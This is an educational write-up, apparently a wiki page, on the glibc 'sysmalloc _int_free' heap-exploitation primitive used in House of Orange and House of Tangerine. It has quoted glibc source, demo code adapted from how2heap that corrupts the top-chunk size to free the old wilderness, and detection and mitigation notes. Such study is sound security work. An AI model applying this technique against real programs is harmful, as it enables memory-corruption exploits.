# sysmalloc int_free

> Corrupt the top chunk's size so that growing the heap makes `sysmalloc` `_int_free()` the old wilderness, planting a nearly arbitrary bin without ever calling `free()`.

## Mechanism

!!! note
    When `malloc` cannot satisfy a request from the top chunk, it calls
    `sysmalloc` to extend the heap (via `sbrk`/`mmap`). If the new memory is
    **not contiguous** with the old top — or if the old top cannot simply be
    grown — `sysmalloc` cannot reuse the old wilderness in place. Instead it
    seals it off with a *double fencepost* and releases the remainder back to
    the allocator with `_int_free (av, old_top, 1)`.

    In glibc 2.35 `sysmalloc` (malloc/malloc.c) the relevant tail reads:

    ```c
    if (old_size != 0)
      {
        old_size = (old_size - 2 * CHUNK_HDR_SZ) & ~MALLOC_ALIGN_MASK;
        set_head (old_top, old_size | PREV_INUSE);
        set_head (chunk_at_offset (old_top, old_size),
                  CHUNK_HDR_SZ | PREV_INUSE);
        set_head (chunk_at_offset (old_top, old_size + CHUNK_HDR_SZ),
                  CHUNK_HDR_SZ | PREV_INUSE);
        /* If possible, release the rest. */
        if (old_size >= MINSIZE)
          _int_free (av, old_top, 1);
      }
    ```

    The key invariant the attacker subverts: the *size of the top chunk is read
    from inline heap metadata* that an overflow can reach. `sysmalloc` only
    requires the corrupted size to remain **page-aligned** (it is used to derive
    the new `brk`), and `_int_free` of the old top runs with the
    `have_lock`/`is_top` flag set, so it skips the size-sanity that a normal
    `free()` would apply. The freed "old top" lands in an unsorted/large bin of
    a size you chose.

This is the engine behind **House of Orange** and **House of Tangerine**: it
turns a single linear overflow of the top-chunk size field into a freed chunk,
which can then be reclaimed (giving overlapping allocations) or pumped through
the unsorted-bin attack — all without an explicit `free()` call.

## Walkthrough

From shellphish how2heap `sysmalloc_int_free.c` (tested on glibc 2.27–2.39).
The plan: shrink the top-chunk size so the *remaining* wilderness is smaller
than the next request, forcing heap growth and freeing the old top.

```c
#define CHUNK_HDR_SZ   (sizeof(size_t)*2)
#define MALLOC_ALIGN   0x10
#define FENCEPOST      (2*CHUNK_HDR_SZ)
#define CHUNK_FREED_SIZE 0x150            // size we want the freed bin to be

// 1. allocate a chunk that sits just below the top chunk
new = malloc(allocated_size);
size_t *top_size_ptr = &new[(allocated_size/sizeof(size_t)) - 1
                            + (MALLOC_ALIGN/sizeof(size_t))];

// 2. linear overflow corrupts the top-chunk size: keep it PAGE-aligned
size_t top_size     = *top_size_ptr;
size_t new_top_size = top_size & PAGE_MASK;   // e.g. round down to 0x...000
*top_size_ptr = new_top_size;

// 3. request more than the (now smaller) top can give -> heap growth
old = new;
new = malloc(CHUNK_FREED_SIZE + 0x10);        // triggers sysmalloc -> _int_free(old_top)

// the old top (minus fenceposts) is now a freed 0x150 chunk:
//   freed_top_size == (new_top_size - FENCEPOST) & ~0xf == 0x150
```

Reclaiming the freed wilderness overlaps it with `new`:

```c
old = new;
new = malloc(CHUNK_FREED_SIZE - CHUNK_HDR_SZ);   // FREED_SIZE
assert((size_t)old > (size_t)new);               // allocated *below* old: into freed top
```

**Expected output:** the demo prints the probed top size, the corrupted
page-aligned size, then asserts that the reallocation address falls inside the
region that used to be the top chunk — proving the old top was freed and reused.

!!! warning
    The corrupted top size **must stay page-aligned** — `sysmalloc` feeds it
    into the `brk` arithmetic, and a non-page-aligned value desynchronizes the
    heap and crashes. Keep the low `PAGE_MASK` bits identical to the original;
    only the high bits change. The freed size also has to satisfy
    `old_size >= MINSIZE` after the two fenceposts are carved out.

## Detection

The corrupted top-chunk size is detectable: a top chunk whose size is not
contiguous with `av->system_mem`, or that has shrunk between requests, is
anomalous. `glibc`'s own `checktop`/`assert` paths and tools like
`malloc_check`/AddressSanitizer flag the inconsistent wilderness.

## Mitigation

- glibc tightened top-chunk handling over time (`malloc(): corrupted top size`
  in the normal extend path), but the `sysmalloc` `_int_free` route persists in
  modern glibc because the freed old-top is trusted as `is_top`.
- The real defense is preventing the linear overflow that reaches the top size
  field — guard pages and intra-heap canaries raise the bar.

## References

- [sysmalloc_int_free.c (shellphish/how2heap, glibc_2.35)](https://github.com/shellphish/how2heap/blob/master/glibc_2.35/sysmalloc_int_free.c)
- [glibc 2.35 malloc/malloc.c — sysmalloc fencepost + `_int_free (av, old_top, 1)`](https://raw.githubusercontent.com/bminor/glibc/glibc-2.35/malloc/malloc.c)
- [glibc-2.39 malloc.c sysmalloc (bootlin elixir, L2913)](https://elixir.bootlin.com/glibc/glibc-2.39/source/malloc/malloc.c#L2913)
